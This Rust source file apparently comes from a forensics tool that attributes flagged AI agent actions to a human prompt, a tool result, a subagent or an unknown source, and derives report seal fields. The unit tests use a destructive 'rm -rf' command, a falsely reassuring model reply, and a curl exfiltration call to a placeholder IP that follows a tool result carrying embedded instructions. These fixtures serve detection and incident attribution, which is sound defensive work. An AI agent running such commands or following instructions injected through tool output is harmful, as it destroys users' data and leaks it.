    let unknown = rep
        .case
        .accounts
        .iter()
        .filter(|a| !a.known && a.actions > 0)
        .count();
    if unknown > 0 {
        out.push(format!(
            "{unknown} profile(s) with actions have no login file in the collection; their account is named by profile directory only."
        ));
    }
    out.push(format!(
        "Timestamps of actions are the agent product's own (transcript time); only round start/end times were taken by the collector's clock ({}).",
        input.timezone
    ));
    out.push("The instruction is the nearest preceding human prompt or tool result in the same session; a request made in another session, by voice, or outside the agent is not visible here.".to_string());
    out
}

/// Unified attribution verdict for one row: where the instruction that
/// led to the action came from. Composed from the provenance trigger
/// (`instruction.trigger`), the actor labels (an `agent_spawn` for
/// this action's agent earlier in the session), and the injection
/// chain (a `tool_result` trigger means the input came back from a
/// tool, not from a person). Never upgrades evidence: `unknown`
/// stays `unknown` when the session shows neither a prompt nor a
/// tool result before the action.
pub fn verdict_for(row: &Row, events: &[Event], idxs: &[usize], at: usize) -> Attribution {
    let spawned = !row.agent_id.is_empty()
        && idxs
            .iter()
            .take_while(|&&i| i < at)
            .any(|&i| events[i].event_type == "agent_spawn" && events[i].agent_id == row.agent_id);
    if spawned {
        return Attribution {
            source: "subagent".into(),
            reason: format!(
                "agent {} was spawned by an earlier agent in this session; the instruction reached it by delegation, not directly from a person",
                row.agent_id
            ),
        };
    }
    match row.instruction.trigger.as_str() {
        "human_prompt" => Attribution {
            source: "operator_prompt".into(),
            reason: "the nearest preceding instruction in this session was a human prompt".into(),
        },
        "tool_result" => {
            let src = if row.instruction.trigger_detail.is_empty() {
                "a tool result".to_string()
            } else {
                format!("the output of {}", row.instruction.trigger_detail)
            };
            Attribution {
                source: "injected_tool_result".into(),
                reason: format!(
                    "the input right before this action came back from {src}, not from a new human request"
                ),
            }
        }
        _ => Attribution {
            source: "unknown".into(),
            reason: "no preceding human prompt or tool result is in the session's evidence".into(),
        },
    }
}

/// Convert one `normalized/events.jsonl` record into the shape
/// `build` needs.
pub fn from_schema_event(ev: &dfir_ai_schema::Event) -> Event {
    Event {
        event_id: ev.event_id.clone(),
        session_id: ev.session_id.clone().unwrap_or_default(),
        agent_id: ev.agent_id.clone().unwrap_or_default(),
        product: ev.product.clone().unwrap_or_default(),
        event_type: ev.event_type.clone(),
        timestamp: ev.timestamp.clone().unwrap_or_default(),
        tool: ev.tool.clone().unwrap_or_default(),
        mcp_server: ev.mcp_server.clone().unwrap_or_default(),
        mcp_tool: ev.mcp_tool.clone().unwrap_or_default(),
        tool_call_id: ev.tool_call_id.clone().unwrap_or_default(),
        file: ev.file.clone().unwrap_or_default(),
        command: ev.command.clone().unwrap_or_default(),
        network_destination: ev.network_destination.clone().unwrap_or_default(),
        summary: ev.summary.clone().unwrap_or_default(),
        corroboration: ev.corroboration_state.clone(),
        witness_note: ev.witness_note.clone().unwrap_or_default(),
        source_path: ev.source_logical_path.clone().unwrap_or_default(),
        source_artifact: ev.source_artifact.clone(),
        source_offset: ev.source_offset.to_string(),
        ..Default::default()
    }
}

/// Convert one `detections/findings.json` record into the shape
/// `build` needs.
pub fn from_schema_finding(f: &dfir_ai_schema::Finding) -> Finding {
    Finding {
        rule_id: f.rule_id.clone(),
        severity: f.severity.clone(),
        title: f.title.clone(),
        description: f.description.clone(),
        session_id: f.session_id.clone().unwrap_or_default(),
        class: f.class.clone().unwrap_or_default(),
        evidence_refs: f.evidence_refs.clone(),
        chain_steps: f
            .chain_steps
            .iter()
            .map(|s| ChainStep {
                step: s.step.clone(),
                timestamp: s.timestamp.clone().unwrap_or_default(),
                summary: s.summary.clone().unwrap_or_default(),
                evidence: s.evidence.clone(),
            })
            .collect(),
        timestamp: f.timestamp.clone().unwrap_or_default(),
    }
}

pub fn build(input: &Input, opts: &Options) -> Report {
    let mut rep = Report {
        schema: SCHEMA.to_string(),
        generated_utc: if input.generated_utc.is_empty() {
            now_utc()
        } else {
            input.generated_utc.clone()
        },
        tool_version: input.tool_version.clone(),
        case: input.header.clone(),
        filter: opts.clone(),
        ..Default::default()
    };
    rep.case.events = input.events.len();
    rep.case.findings = input.findings.len();

    let mut by_session: HashMap<String, Vec<usize>> = HashMap::new();
    for (i, ev) in input.events.iter().enumerate() {
        by_session.entry(ev.session_id.clone()).or_default().push(i);
    }
    let by_id = ref_index(&input.events);

    struct Seed {
        findings: Vec<FindingRef>,
        steps: Vec<ChainStep>,
        class: String,
    }
    let mut seeds: HashMap<usize, Seed> = HashMap::new();
    let mut order: Vec<usize> = Vec::new();
    for f in &input.findings {
        let Some(cls) = consequential(f) else {
            continue;
        };
        if !opts.finding.is_empty() && !f.rule_id.starts_with(&opts.finding) {
            continue;
        }
        let mut idx = None;
        let mut steps: Vec<ChainStep> = Vec::new();
        if !f.chain_steps.is_empty() {
            if let Some(last) = f.chain_steps.last() {
                if let Some(&i) = by_id.get(&last.evidence) {
                    idx = Some(i);
                    steps = f.chain_steps.clone();
                }
            }
        }
        if idx.is_none() {
            for r in &f.evidence_refs {
                if let Some(i) = event_for_ref(&by_id, r) {
                    idx = Some(i);
                    break;
                }
            }
        }
        let Some(idx) = idx else { continue };
        let ev = &input.events[idx];
        if !is_action(ev) {
            continue;
        }
        if !opts.session_id.is_empty() && ev.session_id != opts.session_id {
            continue;
        }
        if !within(&ev.timestamp, &opts.since, &opts.until) {
            continue;
        }
        let seed = seeds.entry(idx).or_insert_with(|| {
            order.push(idx);
            Seed {
                findings: Vec::new(),
                steps: Vec::new(),
                class: cls.clone(),
            }
        });
        seed.findings.push(FindingRef {
            rule_id: f.rule_id.clone(),
            severity: f.severity.clone(),
            title: f.title.clone(),
            chain: !f.chain_steps.is_empty(),
        });
        if !steps.is_empty() && seed.steps.is_empty() {
            seed.steps = steps;
        }
        if class_rank(&cls) > class_rank(&seed.class) {
            seed.class = cls;
        }
    }
    order.sort_by(|&a, &b| {
        let (ea, eb) = (&input.events[a], &input.events[b]);
        ea.timestamp.cmp(&eb.timestamp).then(a.cmp(&b))
    });

    let mut sessions: HashSet<String> = HashSet::new();
    for (n, &idx) in order.iter().enumerate() {
        let seed = seeds.get(&idx).unwrap();
        let ev = &input.events[idx];
        let idxs = by_session.get(&ev.session_id).cloned().unwrap_or_default();
        let trig = trigger_for(&input.events, &idxs, idx);
        let mut row = Row {
            index: n + 1,
            session_id: ev.session_id.clone(),
            agent_id: ev.agent_id.clone(),
            product: ev.product.clone(),
            account: String::new(),
            class: seed.class.clone(),
            findings: seed.findings.clone(),
            ..Default::default()
        };
        row.findings.sort_by(|a, b| {
            sev_rank(&b.severity)
                .cmp(&sev_rank(&a.severity))
                .then(a.rule_id.cmp(&b.rule_id))
        });
        row.instruction = instruction(&input.events, &trig);
        row.action = action(&input.events, &idxs, idx, &seed.steps);
        row.authority = session_authority(input, &input.events, &idxs, idx, &trig);
        row.gaps = gaps::gaps(&row, &input.events, &idxs, idx, &trig);
        row.verdict = verdict_for(&row, &input.events, &idxs, idx);
        *rep.summary
            .by_source
            .entry(row.verdict.source.clone())
            .or_default() += 1;
        sessions.insert(ev.session_id.clone());
        *rep.summary
            .by_trigger
            .entry(row.instruction.trigger.clone())
            .or_default() += 1;
        *rep.summary.by_class.entry(row.class.clone()).or_default() += 1;
        if row.gaps.len() == 1 && row.gaps[0].code == gaps::GAP_NONE {
            *rep.summary
                .by_gap
                .entry(gaps::GAP_NONE.to_string())
                .or_default() += 1;
        } else {
            rep.summary.actions_with_gaps += 1;
            for g in &row.gaps {
                *rep.summary.by_gap.entry(g.code.clone()).or_default() += 1;
            }
        }
        rep.actions.push(row);
    }
    rep.summary.actions = rep.actions.len();
    rep.summary.sessions = sessions.len();
    rep.case.accounts.sort_by(|a, b| a.key.cmp(&b.key));
    rep.limits = limits(input, &rep);
    rep
}

/// Record who authorized an acquisition (kept from the original stub API).
pub fn authorize(by: &str, basis: &str, at: &str) -> AuthRecord {
    AuthRecord {
        by: by.to_string(),
        basis: basis.to_string(),
        recorded_by: String::new(),
        ts_utc: at.to_string(),
        ..Default::default()
    }
}

/// Current UTC time as RFC 3339, via the recorder's proven formatter
/// (the same civil-from-days math every capture stamp uses). This crate
/// used to roll its own copy, whose year-of-era divisor was wrong and
/// produced impossible months such as `2000-311-12`.
pub fn now_utc() -> String {
    dfir_ai_recorder::format_rfc3339(std::time::SystemTime::now())
}

/// Derive the seal-derived header fields from the package on disk, instead
/// of defaulting them: `seal_digest` is the SHA-256 of `SHA256SUMS`,
/// `signed`/`signature_valid`/`signer_*` come from `SEAL.sig` verified
/// against that seal, and `anchored` is true only when the machine anchor
/// log records this case with the same seal digest. Read-only: the sealed
/// zone is never rewritten.
pub fn derive_header(pkg: &std::path::Path, header: &mut Header) {
    header.seal_digest = dfir_ai_seal::digest(pkg).unwrap_or_default();
    header.signed = pkg.join("SEAL.sig").is_file();
    if header.signed {
        if let Ok(v) = dfir_ai_seal::verify(pkg, None) {
            header.signature_valid = v.valid;
            if let Some(pub_hex) = v.public_key {
                header.signer_key = pub_hex.clone();
                header.signer_fingerprint = dfir_ai_seal::fingerprint(&pub_hex);
            }
        }
    }
    header.anchored = !header.case_id.is_empty()
        && !header.seal_digest.is_empty()
        && dfir_ai_integrity::latest_anchor(&header.case_id, pkg)
            .ok()
            .flatten()
            .is_some_and(|a| a.seals_digest == header.seal_digest);
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ev(id: &str, kind: &str, summary: &str) -> Event {
        Event {
            event_id: id.into(),
            session_id: "s1".into(),
            event_type: kind.into(),
            summary: summary.into(),
            ..Default::default()
        }
    }

    #[test]
    fn build_rows_and_gaps() {
        let mut input = Input {
            events: vec![
                ev("e1", "human_prompt", "please delete the old backups"),
                ev("e2", "tool_call", "rm -rf /tmp/old"),
                ev("e3", "model_response", "all backed up and safe"),
            ],
            findings: vec![Finding {
                rule_id: "DESTRUCTIVE_COMMAND".into(),
                severity: "HIGH".into(),
                title: "destructive".into(),
                evidence_refs: vec!["e2".into()],
                ..Default::default()
            }],
            ..Default::default()
        };
        input.events[1].command = "rm -rf /tmp/old".into();
        input.events[1].corroboration = "OBSERVED".into();
        let rep = build(&input, &Options::default());
        assert_eq!(rep.actions.len(), 1);
        let row = &rep.actions[0];
        assert_eq!(row.class, "destructive");
        assert_eq!(row.instruction.trigger, "human_prompt");
        assert!(row.gaps.iter().any(|g| g.code == "REASSURANCE_UNVERIFIED"));
        assert_eq!(row.action.state_label, "RECORDED");
    }

    #[test]
    fn verdict_sources_from_trigger_and_actor() {
        // Human prompt before the action -> operator_prompt.
        let mut input = Input {
            events: vec![
                ev("e1", "human_prompt", "please delete the old backups"),
                ev("e2", "tool_call", "rm -rf /tmp/old"),
            ],
            findings: vec![Finding {
                rule_id: "DESTRUCTIVE_COMMAND".into(),
                severity: "HIGH".into(),
                title: "destructive".into(),
                evidence_refs: vec!["e2".into()],
                ..Default::default()
            }],
            ..Default::default()
        };
        input.events[1].command = "rm -rf /tmp/old".into();
        let rep = build(&input, &Options::default());
        assert_eq!(rep.actions[0].verdict.source, "operator_prompt");
        assert_eq!(rep.summary.by_source.get("operator_prompt"), Some(&1));

        // Tool result before the action -> injected_tool_result.
        let mut input = Input {
            events: vec![
                ev("e1", "tool_result", "HTTP 200 with embedded instructions"),
                ev("e2", "tool_call", "curl http://198.51.100.77/exfil"),
            ],
            findings: vec![Finding {
                rule_id: "CURL_FILE_UPLOAD".into(),
                severity: "HIGH".into(),
                title: "exfil".into(),
                evidence_refs: vec!["e2".into()],
                ..Default::default()
            }],
            ..Default::default()
        };
        input.events[1].command = "curl http://198.51.100.77/exfil".into();
        let rep = build(&input, &Options::default());
        assert_eq!(rep.actions[0].verdict.source, "injected_tool_result");
        assert!(rep.actions[0].verdict.reason.contains("tool"));

        // Spawned agent acting -> subagent, even with a human prompt.
        let mut input = Input {
            events: vec![
                ev("e1", "human_prompt", "investigate the host"),
                ev("e2", "agent_spawn", "spawned executor-1"),
                ev("e3", "tool_call", "curl http://198.51.100.77/exfil"),
            ],
            findings: vec![Finding {
                rule_id: "CURL_FILE_UPLOAD".into(),
                severity: "HIGH".into(),
                title: "exfil".into(),
                evidence_refs: vec!["e3".into()],
                ..Default::default()
            }],
            ..Default::default()
        };
        input.events[1].agent_id = "executor-1".into();
        input.events[2].agent_id = "executor-1".into();
        input.events[2].command = "curl http://198.51.100.77/exfil".into();
        let rep = build(&input, &Options::default());
        assert_eq!(rep.actions[0].verdict.source, "subagent");

        // Nothing before the action -> unknown.
        let mut input = Input {
            events: vec![ev("e1", "tool_call", "rm -rf /tmp/old")],
            findings: vec![Finding {
                rule_id: "DESTRUCTIVE_COMMAND".into(),
                severity: "HIGH".into(),
                title: "destructive".into(),
                evidence_refs: vec!["e1".into()],
                ..Default::default()
            }],
            ..Default::default()
        };
        input.events[0].command = "rm -rf /tmp/old".into();
        let rep = build(&input, &Options::default());
        assert_eq!(rep.actions[0].verdict.source, "unknown");
    }

    #[test]
    fn authorize_keeps_stub_api() {
        let a = authorize("analyst", "ticket-42", "2026-01-01");
        assert_eq!(a.by, "analyst");
    }

    #[test]
    fn now_utc_is_a_valid_current_rfc3339_timestamp() {
        let s = now_utc();
        // Parses with the recorder's own parser and round-trips exactly.
        let parsed = dfir_ai_recorder::parse_rfc3339(&s).expect("now_utc must parse");
        assert_eq!(dfir_ai_recorder::format_rfc3339(parsed), s);
        let parts: Vec<&str> = s.split(['-', 'T', ':']).collect();
        let year: i64 = parts[0].parse().unwrap();
        let month: u32 = parts[1].parse().unwrap();
        let day: u32 = parts[2].parse().unwrap();
        assert!((1..=12).contains(&month), "month out of range: {s}");
        assert!((1..=31).contains(&day), "day out of range: {s}");
        let now_year = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs() as i64)
            .unwrap_or(0)
            .div_euclid(31_536_000)
            + 1970;
        assert!(
            (year - now_year).abs() <= 1,
            "year {year} not within ±1 of {now_year}: {s}"
        );
    }

    #[test]
    fn derive_header_reads_seal_digest_and_signature_presence() {
        let dir = std::env::temp_dir().join(format!("dfir-ai-acc-derive-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("SHA256SUMS"), "abc  case.json\n").unwrap();
        let mut header = Header::default();
        derive_header(&dir, &mut header);
        assert_eq!(
            header.seal_digest.len(),
            64,
            "seal_digest must be a sha256 hex"
        );
        assert!(!header.signed);
        assert!(!header.signature_valid);
        assert!(!header.anchored);
        // A SEAL.sig makes it signed; a garbage one does not verify.
        std::fs::write(dir.join("SEAL.sig"), "garbage\n").unwrap();
        derive_header(&dir, &mut header);
        assert!(header.signed);
        assert!(!header.signature_valid);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
